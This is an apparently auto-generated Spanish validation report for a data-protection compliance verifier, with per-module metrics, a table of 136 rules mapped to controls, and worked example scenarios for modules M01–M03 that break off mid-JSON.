# Consolidado de validación de los módulos M01–M12

> Generado por `scripts/gen_validacion.py`; no editar a mano. Cada cifra sale de escenarios ejecutados con el verificador real sobre entradas sintéticas (`tests/validation/`). No es cobertura legal: `legal_conclusion` es siempre `not_determined`.

**12 módulos · 136 reglas · 566 escenarios.** Cada escenario fija lo que la herramienta hace hoy y lo contrasta con lo que exige el SPEC; las diferencias quedan como brechas pendientes en esta edición.

## 1. Resumen por módulo

| Módulo | Reglas | E% SPEC | R% propia | Índice | Escenarios | Brechas (crít/mayor/menor) | Pass indebido | `pass` del módulo |
|---|---|---|---|---|---|---|---|---|
| [M01](M01.md) inventario de datos y destinos | 10 | 100% | 100% (10/10) | 100% | 40 | 0/0/0 | 0 | con reservas |
| [M02](M02.md) exposición en observabilidad | 6 | 100% | 83% (5/6) | 100% | 40 | 0/0/0 | 0 | con reservas |
| [M03](M03.md) datos productivos en pruebas | 5 | 100% | 0% (0/5) | 100% | 28 | 0/0/0 | 0 | con reservas |
| [M04](M04.md) almacenamiento de contraseñas | 6 | 94% | 83% (5/6) | 93% | 41 | 0/1/0 | 0 | con reservas |
| [M05](M05.md) autorización y finalidad | 19 | 100% | 47% (9/19) | 100% | 73 | 0/0/0 | 0 | con reservas |
| [M06](M06.md) respaldos y restauración | 7 | 100% | 43% (3/7) | 100% | 40 | 0/0/0 | 0 | con reservas |
| [M07](M07.md) ejercicio de derechos | 12 | 100% | 67% (8/12) | 100% | 46 | 0/0/0 | 0 | con reservas |
| [M08](M08.md) finalidad, fundamento y condiciones previas | 15 | 100% | 60% (9/15) | 100% | 51 | 0/0/0 | 0 | con reservas |
| [M09](M09.md) supresión y restricción | 12 | 100% | 58% (7/12) | 100% | 46 | 0/0/0 | 0 | con reservas |
| [M10](M10.md) destinos y transferencias | 9 | 100% | 78% (7/9) | 100% | 41 | 0/0/0 | 0 | con reservas |
| [M11](M11.md) TLS, cifrado, secretos y rotación | 10 | 100% | 80% (8/10) | 100% | 50 | 0/0/0 | 0 | con reservas |
| [M12](M12.md) EIPD y expedientes especiales | 25 | 100% | 8% (2/25) | 100% | 70 | 0/0/0 | 0 | con reservas |
| **Total** | 136 | — | 54% (73/136) | — | 566 | 0/1/0 | 0 | — |

## 2. Cómo se leen las cifras y cómo se valida

- **E% SPEC:** cada exigencia del módulo (derivada de su sección del SPEC) suma 1 si todos sus escenarios conforman, 0,5 si algunos, 0 si ninguno. Mide qué parte de lo que el SPEC pide hace la herramienta en lo examinado.
- **R% propia:** porcentaje de reglas que el verificador evalúa **sin depender de lo que aporta el operador** (clases *observa* y *ejecuta*). Una regla de baja R% no es mala: significa que su veredicto descansa en un reporte aportado y, por la regla del proyecto, un reporte aportado no es prueba ejecutada.
- **Índice:** conformes / (conformes + pesos de brechas), con peso crítica=5, mayor=3, menor=1. Métrica interna para comparar módulos; no es normativa.
- **Pass indebido:** escenarios con brecha en los que el módulo resulta `pass` aunque el SPEC pide detectar algo o declarar un límite. **`pass` del módulo:** *no confiable* si hay una brecha crítica; *con reservas* en el resto (un `pass` siempre significa 'sin hallazgos en lo examinado').
- **Severidad de las brechas:** *crítica* = el módulo aprueba un defecto que el SPEC exige detectar sin que el reporte lo advierta; *mayor* = falta una capacidad o un pass vacuo que el operador no puede notar; *menor* = ruido, falso positivo o inconsistencia que no lleva a aprobar.

**Clases de regla** (según el origen de los casos que producen sus escenarios):

- *observa*: el verificador observa por sí mismo el repositorio (código, esquemas, manifiestos, OpenAPI).
- *ejecuta*: el verificador ejecuta la prueba con una sonda real (`executed_by_verifier`).
- *aportada, sonda disponible*: en los escenarios solo analiza un reporte que aporta el operador, pero existe una sonda registrada que puede ejecutar la prueba (necesita un objetivo de ensayo y casos del operador).
- *aportada, sonda ausente*: solo analiza un reporte que aporta el operador y la sonda que debería ejecutar la prueba no está registrada.
- *aportada*: solo analiza archivos o reportes que aporta el operador (`provided_report`), sin que el SPEC pida una sonda propia.
- *sin escenario*: ningún escenario la ejercita todavía.

**Origen de la evidencia:** `static_inspection` (el verificador lo observó), `provided_report` (aportado por el operador; no es prueba ejecutada), `executed_by_verifier` (sondas `tls-handshake`, `sbom-syft`, `sca-grype`).

**Cómo validar la herramienta:**

```bash
bash scripts/dev.sh test tests/validation        # cada escenario fija lo observado; falla si el comportamiento cambia
bash scripts/dev.sh validation            # regenera docs/validacion/*.md y este consolidado
bash scripts/dev.sh validation M05        # un solo módulo
```

Para añadir un escenario: una entrada `Scenario(...)` en `tests/validation/scenarios_mXX.py` con la entrada sintética, el resultado esperado según el SPEC y lo observado hoy; si la herramienta no cumple, `conforms=False` con `gap` y `severity`. Cuando una brecha se cierre, su escenario falla y debe actualizarse (pasa a conforme y el expediente se regenera).

### Formato de salida

Cada ejecución escribe en `reports_root/<report_id>/`: `context.json`, `cases.json` (un caso por observación: `rule_id`, `status`, `expected`, `observed`, `origin`, `evidence_ids`, `reason_code`), `result.json` (resultado agregado: `technical_result`, `human_review_status`, `legal_conclusion`, `coverage`, `findings` con `control_refs` y `standard_refs`, `limitations`), `evidence-manifest.json` y `report.md`. Estados: `pass`, `fail`, `review_required`, `inconclusive`, `unsupported`; `not_executed` es solo de caso. Reglas: sin evidencia → nunca `pass`; cero casos → nunca `pass`; los reportes no llevan valores sensibles; `planned = executed + not_executed`.

## 3. Reglas, clases y controles

Las 136 reglas con su clase, los controles C01–C27 que las consumen (`control_map`, `agent_proposed`) y los puntos de ficha que las usan (`point_map`).

| Módulo | Regla | Clase | Cond. | Ext. | Controles | Puntos | Escenarios que la ejercitan |
|---|---|---|---|---|---|---|---|
| M01 | `UNCLASSIFIED_FIELD` | observa | no | — | C01, C05, C17, C19, C22, C23, C27 | F01.I01, F01.I05, F03.I01, F03.I02, F03.I06, F03.P04, F09.I01, F09.I07, F10.I01 | 39 |
| M01 | `MISSING_PURPOSE` | observa | no | — | C04, C05 | F03.I01 | 35 |
| M01 | `MISSING_OWNER` | observa | no | — | — | F03.I01 | 35 |
| M01 | `UNREGISTERED_DESTINATION` | observa | no | — | C01, C04, C15, C24 | F01.I05, F03.I06, F08.I01, F08.I04, F10.I01, F10.P01 | 40 |
| M01 | `CHANGE_DECISION_MISSING` | observa | sí | sí | — | — | 1 |
| M01 | `INVENTORY_METADATA_INCOMPLETE` | observa | sí | sí | — | — | 2 |
| M01 | `FIELD_REMOVED` | observa | sí | — | C01 | — | 37 |
| M01 | `FIELD_TYPE_CHANGED` | observa | sí | — | C01 | — | 36 |
| M01 | `PII_UNCATALOGED` | observa | sí | — | C05, C17 | — | 11 |
| M01 | `UNREGISTERED_PERMISSION` | observa | sí | — | C12 | — | 2 |
| M02 | `CANARY_LEAK` | ejecuta | no | — | C05, C11, C12, C17, C18, C19, C22 | F03.I05, F03.P03, F04.I06, F04.P04, F09.I03, F09.I05, F09.P02 | 34 |
| M02 | `AMBIGUOUS_PATTERN` | ejecuta | no | — | C11 | F03.I05 | 33 |
| M02 | `PII_IN_LOG` | aportada | sí | — | C11 | F04.I06 | 5 |
| M02 | `AUDIT_TAMPERING` | ejecuta | sí | — | C12, C13 | F04.I06, F04.P04 | 6 |
| M02 | `PERSONAL_DATA_IN_LOG_CALL` | observa | sí | — | C05, C17, C18 | F03.I05 | 2 |
| M02 | `SINK_UNAVAILABLE` | ejecuta | no | — | C11 | F04.I06 | 39 |
| M03 | `MANIFEST_HASH_MISMATCH` | aportada | no | — | C12 | F10.I03 | 22 |
| M03 | `PROVENANCE_UNKNOWN` | aportada | no | — | C12 | F10.I03 | 26 |
| M03 | `PRODUCTION_COPY_UNAUTHORIZED` | aportada | no | — | C12 | F10.I03 | 25 |
| M03 | `IDENTIFIERS_IN_SYNTHETIC` | aportada | no | — | C12 | F03.I05 | 25 |
| M03 | `PSEUDONYM_AS_ANONYMOUS` | aportada | no | — | C12 | F10.I03 | 25 |
| M04 | `PLAINTEXT_PASSWORD` | observa | no | — | C11, C12 | F04.I05 | 37 |
| M04 | `REVERSIBLE_PASSWORD` | observa | no | — | C11, C12 | F04.I05 | 37 |
| M04 | `FAST_HASH` | observa | no | — | C11, C12 | F04.I05 | 37 |
| M04 | `PARAMETERS_BELOW_BASELINE` | observa | no | — | C11, C12 | F04.I05 | 19 |
| M04 | `UNKNOWN_CREDENTIAL_FORMAT` | observa | no | — | C11, C12 | F04.I05 | 37 |
| M04 | `SALT_REUSE` | aportada | sí | — | C11, C12 | — | 3 |
| M05 | `CROSS_SUBJECT_ACCESS` | ejecuta | no | — | C08, C10, C11, C17, C25 | F01.I02, F04.I02, F04.P01, F06.I02, F06.P01, F07.P04 | 51 |
| M05 | `CROSS_TENANT_ACCESS` | ejecuta | no | — | C11 | F04.I01, F04.P01, F08.I03, F10.P04 | 50 |
| M05 | `FIELD_OVEREXPOSURE` | ejecuta | no | — | C05, C11, C17, C18, C19, C21 | F01.P01, F04.I02, F09.I03, F09.P02 | 52 |
| M05 | `MASS_ASSIGNMENT` | ejecuta | no | — | C05 | F03.I02, F03.P02, F04.I01, F04.P02 | 52 |
| M05 | `PURPOSE_BYPASS` | ejecuta | no | — | C02, C09, C14, C21, C22, C23 | F01.I02, F01.I03, F01.P02, F02.I01, F09.I05 | 52 |
| M05 | `STALE_AUTHORIZATION` | ejecuta | no | — | C11, C12 | F04.I03, F04.P02 | 50 |
| M05 | `POSITIVE_CONTROL` | ejecuta | no | — | C08, C11 | F01.P01, F04.P01, F10.P04 | 51 |
| M05 | `INSUFFICIENT_ROLE_ACCESS` | ejecuta | sí | sí | C08, C11 | — | 9 |
| M05 | `MATRIX_NOT_COVERED` | aportada | sí | — | C08 | — | 3 |
| M05 | `NO_SECURITY_DECLARED` | observa | sí | — | C11, C12 | F01.I03 | 6 |
| M05 | `DEFAULTS_PERMISSIVE` | aportada | sí | — | C05, C20, C26 | F02.I01, F03.I03, F03.P01 | 3 |
| M05 | `SPECIAL_PROFILE_INHERITED` | aportada | sí | — | C20, C26 | — | 4 |
| M05 | `BIOMETRIC_CONTROL_FAILED` | aportada | sí | — | C19 | — | 4 |
| M05 | `AGE_RULE_VIOLATED` | aportada | sí | — | C20 | F09.I04, F09.P03 | 4 |
| M05 | `PRIVILEGED_MFA_NOT_EVIDENCED` | aportada | sí | sí | — | — | 3 |
| M05 | `NO_ROW_LEVEL_SECURITY` | aportada | sí | — | C11, C17, C18 | F04.I01 | 7 |
| M05 | `PERMISSIVE_POLICY` | aportada | sí | — | C11, C17, C18 | F04.I01 | 3 |
| M05 | `UNAUTHENTICATED_GRANT_ON_PERSONAL_TABLE` | aportada | sí | — | C11, C17, C18 | F04.I02 | 4 |
| M05 | `PUBLIC_OBJECT_STORAGE` | aportada | sí | — | C11, C18 | F04.I02 | 3 |
| M06 | `BACKUP_JOB_FAILED` | aportada | no | — | C12 | F10.I08 | 38 |
| M06 | `EXCESSIVE_BACKUP_ACCESS` | aportada | no | — | C12 | — | 37 |
| M06 | `BACKUP_POLICY_MISMATCH` | aportada | no | — | C06 | F04.I07 | 37 |
| M06 | `DELETED_DATA_RESTORED` | ejecuta | no | — | C06, C18 | F04.P05, F05.I06, F05.P04 | 37 |
| M06 | `RECOVERY_OBJECTIVE_MISSED` | ejecuta | no | — | C12, C13 | F04.P05 | 37 |
| M06 | `DEVICE_BACKUP_ENABLED` | observa | sí | — | C06, C18 | — | 4 |
| M06 | `RECOVERY_DIFF` | aportada | sí | — | — | F07.I06, F07.P02 | 3 |
| M07 | `ORIGINAL_RECEIPT_CHANGED` | ejecuta | no | — | C07, C08 | F06.I01, F06.P03 | 44 |
| M07 | `THIRD_PARTY_DATA_EXPOSED` | ejecuta | no | — | C08, C10 | F06.I02, F06.I05, F06.P01, F06.P05 | 43 |
| M07 | `UNSAFE_DELIVERY` | ejecuta | no | — | C08, C10 | F06.I05, F06.P05 | 43 |
| M07 | `IDENTITY_REVIEW_MISSING` | ejecuta | sí | sí | C08 | — | 7 |
| M07 | `REQUEST_HISTORY_INCOMPLETE` | aportada | sí | sí | — | — | 3 |
| M07 | `DEADLINE_CAUSE_ACTOR_MISSING` | aportada | sí | sí | — | — | 6 |
| M07 | `DEADLINE_CRITERION_FAILED` | ejecuta | no | — | C07, C08, C09 | F06.I03, F06.P03 | 43 |
| M07 | `INCOMPLETE_RIGHT_EXECUTION` | ejecuta | no | — | C07, C08, C09, C23 | F06.I04, F06.I06, F06.P02, F06.P04 | 43 |
| M07 | `RECTIFICATION_OVERWRITTEN` | aportada | sí | — | C07, C25 | — | 3 |
| M07 | `PORTABILITY_INCOMPLETE` | aportada | sí | — | C10 | — | 3 |
| M07 | `RIGHT_NOT_IDEMPOTENT` | ejecuta | sí | — | C07 | — | 7 |
| M07 | `RIGHT_CAPABILITY_NOT_FOUND` | observa | sí | — | C08, C10 | F06.I04 | 2 |
| M08 | `PURPOSE_REFERENCE_MISSING` | observa | no | — | C01, C02, C05, C21, C25 | F01.I01, F02.I01 | 50 |
| M08 | `REQUIRED_DECISION_MISSING` | aportada | no | — | C01, C02, C16, C26, C27 | F01.I01, F10.I01, F10.P01 | 50 |
| M08 | `DECISION_SCOPE_MISMATCH` | aportada | no | — | C01, C02, C16, C26 | F01.I01, F08.P05 | 45 |
| M08 | `DECISION_METADATA_INCOMPLETE` | aportada | no | — | C16 | F01.I05 | 45 |
| M08 | `PRECONDITION_NOT_ENFORCED` | ejecuta | no | — | C02, C14, C17, C18, C20, C22, C24 | F01.I03, F01.P04, F09.P01 | 46 |
| M08 | `POSITIVE_CONTROL` | ejecuta | no | — | C02 | F01.P02 | 46 |
| M08 | `GEOLOCATION_EXCEEDS_PURPOSE` | aportada | sí | — | C22 | — | 3 |
| M08 | `CONSENT_ORDERING` | ejecuta | sí | — | C03 | F02.I04, F02.P01, F02.P02, F02.P05 | 9 |
| M08 | `CONSENT_PROPAGATION` | ejecuta | sí | — | C03 | F02.I03, F02.I05, F02.I06, F02.P01, F02.P03, F02.P04 | 5 |
| M08 | `CONSENT_EVENT_FIELDS` | aportada | sí | — | C03 | F02.I02 | 3 |
| M08 | `DEFERRED_REVALIDATION` | ejecuta | sí | — | C03 | F01.I04, F01.P03, F02.I05 | 5 |
| M08 | `NOTICE_METADATA_INCOMPLETE` | ejecuta | sí | sí | — | — | 7 |
| M08 | `CATALOG_ENTRY_INCOMPLETE` | observa | sí | sí | — | — | 2 |
| M08 | `BIOMETRIC_NOTICE_INCOMPLETE` | aportada | sí | sí | — | — | 2 |
| M08 | `NOTICE_VERSION_MISMATCH` | ejecuta | sí | — | C04 | F03.I04, F03.I06, F03.P04 | 7 |
| M09 | `RETENTION_RULE_INCOMPLETE` | observa | sí | sí | — | — | 3 |
| M09 | `EXCEPTION_DECISION_MISSING` | aportada | sí | sí | — | — | 5 |
| M09 | `ACCESSIBLE_RESIDUAL` | ejecuta | no | — | C06, C09, C18, C19 | F05.I03, F05.I05, F05.I07, F05.P01, F05.P05, F06.I04 | 43 |
| M09 | `FALSE_COMPLETION` | ejecuta | no | — | C09 | F05.I04, F05.I07, F05.P02, F06.I06, F06.P04, F08.I06, F08.P04 | 42 |
| M09 | `CONTROL_SUBJECT_AFFECTED` | ejecuta | no | — | C09 | F05.I04, F05.P02, F06.P02 | 43 |
| M09 | `REACTIVATED_AFTER_RESTORE` | ejecuta | no | — | C09 | F05.I06, F05.P04 | 43 |
| M09 | `POSITIVE_CONTROL` | ejecuta | no | — | C09 | F05.P01 | 43 |
| M09 | `ERASURE_NOT_IDEMPOTENT` | ejecuta | sí | — | C09 | — | 6 |
| M09 | `UNACCOUNTED_COPY` | aportada | no | — | C06, C07, C09, C15 | F05.I02, F05.I07, F05.P01 | 44 |
| M09 | `DEFERRED_RESTRICTION` | aportada | sí | — | C03, C09 | F05.I03, F05.P03 | 3 |
| M09 | `RETENTION_BOUNDARY` | aportada | sí | — | C06, C25 | F05.I01 | 3 |
| M09 | `ERASURE_ORPHAN_RISK` | aportada | sí | — | C06, C09 | F05.I02 | 3 |
| M10 | `UNREGISTERED_DESTINATION` | observa | no | — | C14, C15 | F01.I05, F08.I01, F08.I03, F08.P02 | 41 |
| M10 | `DESTINATION_SCOPE_MISMATCH` | ejecuta | no | — | C14, C15, C24 | F08.I02, F08.P01, F09.I03, F09.I05, F09.P02 | 37 |
| M10 | `UNKNOWN_PROCESSING_LOCATION` | observa | no | — | C24 | F08.I04, F08.I05, F08.P05 | 40 |
| M10 | `REGION_OUTSIDE_ALLOWED` | observa | sí | sí | — | — | 3 |
| M10 | `PROVIDER_CONTRACT_METADATA_INCOMPLETE` | observa | sí | sí | — | — | 3 |
| M10 | `PROVIDER_OVERSIGHT_INCOMPLETE` | observa | sí | sí | — | — | 3 |
| M10 | `UNAPPROVED_DESTINATION_NOT_BLOCKED` | ejecuta | no | — | C14, C17, C18, C21, C22, C24 | F01.P04, F08.P02 | 36 |
| M10 | `CONFIG_ACTIVE_AFTER_EXIT` | aportada | sí | — | C15 | F08.I06, F08.P04 | 5 |
| M10 | `REDIRECT_TO_FOREIGN_DESTINATION` | aportada | sí | — | C24 | — | 3 |
| M11 | `AT_REST_ENCRYPTION_NOT_EVIDENCED` | aportada | sí | sí | — | — | 3 |
| M11 | `TLS_BASELINE_FAILED` | ejecuta | no | — | C12, C15 | F04.I04, F04.I07, F10.I08 | 45 |
| M11 | `CERTIFICATE_INVALID` | ejecuta | no | — | C12, C15 | F04.I04, F04.P03 | 47 |
| M11 | `EMBEDDED_SECRET` | observa | no | — | C12, C19 | F04.I04, F10.I03, F10.P03 | 50 |
| M11 | `DECRYPTION_PERMISSION_EXCESSIVE` | ejecuta | no | — | C11, C12 | F04.P03 | 47 |
| M11 | `KEY_ROTATION_FAILED` | ejecuta | no | — | C12, C19 | F04.I04, F04.P03 | 48 |
| M11 | `CIPHERTEXT_TAMPER_ACCEPTED` | ejecuta | no | — | C12, C19 | F04.P03 | 47 |
| M11 | `CLEARTEXT_OR_INSECURE_CLIENT` | observa | sí | — | C12 | — | 2 |
| M11 | `REVOKED_CREDENTIAL_VALID` | ejecuta | sí | — | C12, C13 | F04.I03, F08.I03, F08.I06, F08.P03 | 7 |
| M11 | `ENVIRONMENT_CREDENTIALS_SHARED` | aportada | sí | — | C12 | F10.I03 | 3 |
| M12 | `REQUIRED_ASSESSMENT_MISSING` | aportada | no | — | C16, C26 | F09.I02, F09.P01 | 67 |
| M12 | `ASSESSMENT_SCOPE_MISMATCH` | aportada | no | — | C16 | F09.I02 | 63 |
| M12 | `ASSESSMENT_METADATA_INCOMPLETE` | aportada | no | — | C16 | F09.I07 | 63 |
| M12 | `MISSING_MEASURE_EVIDENCE` | aportada | no | — | C16, C27 | F07.I06 | 63 |
| M12 | `UNRESOLVED_HUMAN_DECISION` | aportada | no | — | C16, C27 | F07.I03, F07.I05, F07.P03, F07.P05, F08.I05, F09.I01, F09.I04, F10.I07 | 69 |
| M12 | `APPLICABILITY_RECORD_INCOMPLETE` | aportada | sí | sí | — | — | 2 |
| M12 | `SENSITIVE_CATEGORY_NOT_ASSESSED` | aportada | sí | sí | C16 | — | 2 |
| M12 | `DOCUMENT_DIGEST_MISMATCH` | aportada | sí | — | C16 | — | 2 |
| M12 | `INCIDENT_SIGNAL_RECEIVED` | ejecuta | sí | — | C13 | F07.I01, F07.P01, F10.I08 | 7 |
| M12 | `INCIDENT_RECORD_INCOMPLETE` | aportada | sí | — | C13 | F07.I02, F07.I04, F07.I05, F07.P04 | 2 |
| M12 | `HUMAN_REVIEW_CHANNEL` | ejecuta | sí | — | C23 | F09.I06, F09.P05 | 3 |
| M12 | `MODEL_VERSION_UNTRACEABLE` | aportada | sí | — | C23 | F09.I06, F09.P04 | 2 |
| M12 | `AUTOMATED_DECISION_SAFEGUARDS_MISSING` | aportada | sí | sí | — | — | 2 |
| M12 | `SAST_EVIDENCE_INCOMPLETE` | aportada | sí | sí | — | — | 2 |
| M12 | `INCIDENT_SIGNAL_DEFINITION_INCOMPLETE` | aportada | sí | sí | — | — | 2 |
| M12 | `CONTAINMENT_EVIDENCE_INCOMPLETE` | aportada | sí | sí | — | — | 2 |
| M12 | `COMMUNICATION_RECORD_INCOMPLETE` | aportada | sí | sí | — | — | 2 |
| M12 | `BUILD_ARTIFACT_MISMATCH` | aportada, sonda disponible | sí | — | C12 | F10.I02, F10.I04, F10.I06, F10.P02, F10.P05 | 13 |
| M12 | `BUILD_TOOL_METADATA_MISSING` | aportada, sonda disponible | sí | — | C12 | F10.I04 | 13 |
| M12 | `BUILD_ADVISORY_STALE` | aportada, sonda disponible | sí | — | C12 | — | 10 |
| M12 | `BUILD_FINDING_REPORTED` | aportada, sonda disponible | sí | — | C12 | F10.I05 | 11 |
| M12 | `CHANGE_REVIEW_EVIDENCE_MISSING` | aportada | sí | — | C12 | F10.I02 | 2 |
| M12 | `FINDING_RETEST_UNLINKED` | aportada | sí | — | C12 | F10.I05 | 3 |
| M12 | `ROLLBACK_EVIDENCE_INCOMPLETE` | aportada | sí | — | C12 | F10.I08, F10.P05 | 2 |
| M12 | `REPEATABILITY_UNDOCUMENTED` | aportada | sí | — | C12 | F10.P05 | 3 |

## 4. Ejemplo trabajado por módulo

Para cada módulo, un escenario con su entrada, los casos que produce, el extracto del `result.json` real y cómo se propaga al control y a la ficha.

### M01 · inventario de datos y destinos — OpenAPI con un campo nuevo sin catalogar

- **Tipo:** defectuoso · **Exigencia:** R2 · **Conformidad:** conforme
- **Esperado según el SPEC:** Candidato `review_required` con localizador archivo#ruta; sin clasificar el campo como personal.
- **Observado:** `technical_result = review_required` · `human_review_status = pending` · casos planned=7 executed=7 not_executed=0
- **Propagación:** control C01 → review_required

Entrada:

Archivo `openapi.json`:

```json
{"openapi": "3.0.0", "info": {"title": "api", "version": "1"}, "paths": {"/users": {"post": {"requestBody": {"content": {"application/json": {"schema": {"$ref": "#/components/schemas/User"}}}}, "responses": {"201": {"description": "ok", "content": {"application/json": {"schema": {"$ref": "#/components/schemas/User"}}}}}}}}, "components": {"schemas": {"User": {"type": "object", "properties": {"email": {"type": "string"}, "name": {"type": "string"}, "birthdate": {"type": "string"}}}}}}
```

Archivo `src/pay.py`:

```
import requests
requests.post('https://api.stripe.com/v1/charges')
```

Referencia del operador (contenido de la clave del check):

```json
{"inventory": [{"component": "openapi", "operation": "POST /users", "direction": "in", "field_path": "email", "type": "string", "classification": "personal", "purpose": "P1", "owner": "team"}, {"component": "openapi", "operation": "POST /users", "direction": "out", "field_path": "email", "type": "string", "classification": "personal", "purpose": "P1", "owner": "team"}, {"component": "openapi", "operation": "POST /users", "direction": "in", "field_path": "name", "type": "string", "classification": "personal", "purpose": "P1", "owner": "team"}, {"component": "openapi", "operation": "POST /users", "direction": "out", "field_path": "name", "type": "string", "classification": "personal", "purpose": "P1", "owner": "team"}], "destinations": [{"destination_key": "api.stripe.com", "purpose": "pagos", "owner": "team"}]}
```

Casos observados:

| Regla | Estado | Origen | Nº | Observación (primer caso) |
|---|---|---|---|---|
| `M01.UNCLASSIFIED_FIELD` | review_required | static_inspection | 2 | campo nuevo openapi/POST /users/in/birthdate (string) sin catalogar en openapi.json#/paths//users/post/request |
| passed | passed | — | 5 | `FIELD_REMOVED`, `FIELD_TYPE_CHANGED`, `MISSING_OWNER`, `MISSING_PURPOSE`, `UNREGISTERED_DESTINATION` |

Limitaciones declaradas:

- Campos: JSON Schema, OpenAPI, columnas de SQL de esquema declarado en data_sources y, por nombre de campo, modelos de código (paquetes de patrones). Destinos: sólo URL literales y SDK de la tabla declarada (sentry, fireb
- Código analizado: 1 archivo(s) con el paquete «python» (modelos: Pydantic/SQLModel/dataclass/TypedDict/NamedTuple/SQLAlchemy/Django (campos con tipo); rutas: decoradores FastAPI/Starlette (get/post/…), Flask/Blueprint (r
- 4 regla(s) condicional(es) sin material en las entradas: no evaluadas.

Extracto del `result.json` real:

```json
{
 "technical_result": "review_required",
 "human_review_status": "pending",
 "legal_conclusion": "not_determined",
 "execution_status": "completed",
 "coverage": {
  "planned": 7,
  "executed": 7,
  "passed": 5,
  "failed": 0,
  "review_required": 2,
  "inconclusive": 0,
  "not_executed": 0
 },
 "findings": [
  {
   "rule_id": "M01.UNCLASSIFIED_FIELD",
   "status": "candidate_requires_review",
   "observed": "campo nuevo openapi/POST /users/in/birthdate (string) sin catalogar en openapi.json#/paths//users/post/requestBody",
   "control_refs": [
    "C01",
    "C05",
    "C17",
    "C19",
    "C22",
    "C23",
    "C27",
    "F01",
    "F03",
    "F04",
    "F07",
    "F08",
    "F09",
    "F10"
   ]
  },
  {
   "rule_id": "M01.UNCLASSIFIED_FIELD",
   "status": "candidate_requires_review",
   "observed": "campo nuevo openapi/POST /users/out/birthdate (string) sin catalogar en openapi.json#/paths//users/post/responses/201",
   "control_refs": [
    "C01",
    "C05",
    "C17",
    "C19",
    "C22",
    "C23",
    "C27",
    "F01",
    "F03",
    "F04",
    "F07",
    "F08",
    "F09",
    "F10"
   ]
  }
 ],
 "findings_total": 2,
 "limitations": [
  "Campos: JSON Schema, OpenAPI, columnas de SQL de esquema declarado en data_sources y, por nombre de campo, modelos de código (paquetes de pa",
  "Código analizado: 1 archivo(s) con el paquete «python» (modelos: Pydantic/SQLModel/dataclass/TypedDict/NamedTuple/SQLAlchemy/Django (campos "
 ]
}
```

### M02 · exposición en observabilidad — Canario exacto en el sink prohibido

- **Tipo:** defectuoso · **Exigencia:** R2 · **Conformidad:** conforme
- **Esperado según el SPEC:** fail en M02.CANARY_LEAK con localizador archivo:línea.
- **Observado:** `technical_result = fail` · `human_review_status = pending` · casos planned=4 executed=4 not_executed=0
- **Propagación:** control C05 → fail

Entrada:

Evidencia `logs/app.log`:

```
INFO ok
INFO user SYNTH_run1_case1 created
```

Evidencia `logs/audit.log`:

```
SYNTH_run1_case1
```

Referencia del operador (contenido de la clave del check):

```json
{"canaries": ["SYNTH_run1_case1"], "sinks": [{"sink_id": "app", "path": "logs/app.log", "allowed": false}, {"sink_id": "audit", "path": "logs/audit.log", "allowed": true}]}
```

Casos observados:

| Regla | Estado | Origen | Nº | Observación (primer caso) |
|---|---|---|---|---|
| `M02.CANARY_LEAK` | failed | provided_report | 1 | canario SYNTH_run1_case1 presente en sink prohibido app (línea 2) |
| passed | passed | — | 3 | `AMBIGUOUS_PATTERN`, `SINK_UNAVAILABLE`×2 |

Limitaciones declaradas:

- Logging en código: 0 llamada(s) examinadas; nombres de registros completos genéricos (M02.log_object_names no declarado); PII por nombre de variable (PII.field_keywords). Solo identificadores, nunca valores.
- M02.PII_IN_LOG no evaluada: la referencia no aporta reference.PII.patterns (criterio del operador).
- Matriz ruta/sink de ensayo activo no ejecutada: se inspeccionan exportaciones aportadas dentro de su ventana declarada.
- Evidencia externa sin huellas completas verificadas contra evidence_digests.
- 3 regla(s) condicional(es) sin material en las entradas: no evaluadas.

Extracto del `result.json` real:

```json
{
 "technical_result": "fail",
 "human_review_status": "pending",
 "legal_conclusion": "not_determined",
 "execution_status": "completed",
 "coverage": {
  "planned": 4,
  "executed": 4,
  "passed": 3,
  "failed": 1,
  "review_required": 0,
  "inconclusive": 0,
  "not_executed": 0
 },
 "findings": [
  {
   "rule_id": "M02.CANARY_LEAK",
   "status": "confirmed_technical_failure",
   "observed": "canario SYNTH_run1_case1 presente en sink prohibido app (línea 2)",
   "control_refs": [
    "C05",
    "C11",
    "C12",
    "C17",
    "C18",
    "C19",
    "C22",
    "F03",
    "F04",
    "F07",
    "F09",
    "F10"
   ],
   "standard_refs": [
    "OWASP_MASVS@2.1.0:MASVS-PRIVACY-2"
   ]
  }
 ],
 "findings_total": 1,
 "limitations": [
  "Logging en código: 0 llamada(s) examinadas; nombres de registros completos genéricos (M02.log_object_names no declarado); PII por nombre de ",
  "M02.PII_IN_LOG no evaluada: la referencia no aporta reference.PII.patterns (criterio del operador).",
  "Matriz ruta/sink de ensayo activo no ejecutada: se inspeccionan exportaciones aportadas dentro de su ventana declarada."
 ]
}
```

### M03 · datos productivos en pruebas — Dataset declarado sintético con un RUT real

- **Tipo:** defectuoso · **Exigencia:** R5 · **Conformidad:** conforme
- **Esperado según el SPEC:** review_required: no basta con declarar sintético; el valor no se reproduce.
- **Observado:** `technical_result = review_required` · `human_review_status = pending` · casos planned=5 executed=5 not_executed=0
- **Propagación:** punto F03.I05 → review_required

Entrada:

Evidencia `syn.csv`:

```
rut
12.345.678-5
```

Evidencia `provenance.json`:

```json
{"artifact_revision": "release-12", "scope_id": "scope1", "items": [{"dataset_id": "syn", "sha256": "sha256:cf543861db743a0fc7492ac425712826f2a6582e52d5e0bde243fc351beee103", "provenance": "synthetic"}]}
```

Referencia del operador (contenido de la clave del check):

```json
{"datasets": [{"dataset_id": "syn", "path": "syn.csv"}], "required_safeguards": ["encrypted", "retention_limit"]}
```

Casos observados:

| Regla | Estado | Origen | Nº | Observación (primer caso) |
|---|---|---|---|---|
| `M03.IDENTIFIERS_IN_SYNTHETIC` | review_required | provided_report | 1 | syn: declarado synthetic pero contiene ['RUT_VALIDO'] |
| passed | passed | — | 4 | `MANIFEST_HASH_MISMATCH`, `PRODUCTION_COPY_UNAUTHORIZED`, `PROVENANCE_UNKNOWN`, `PSEUDONYM_AS_ANONYMOUS` |

Limitaciones declaradas:

- Muestreo acotado: se inspeccionan hasta 8388608 bytes por dataset; reglas: RUT con dígito verificador válido y correos fuera de dominios sintéticos.
- Evidencia externa sin huellas completas verificadas contra evidence_digests.

Extracto del `result.json` real:

```json
{
 "technical_result": "review_required",
 "human_review_status": "pending",
 "legal_conclusion": "not_determined",
 "execution_status": "completed",
 "coverage": {
  "planned": 5,
  "executed": 5,
  "passed": 4,
  "failed": 0,
  "review_required": 1,
  "inconclusive": 0,
  "not_executed": 0
 },
 "findings": [
  {
   "rule_id": "M03.IDENTIFIERS_IN_SYNTHETIC",
   "status": "candidate_requires_review",
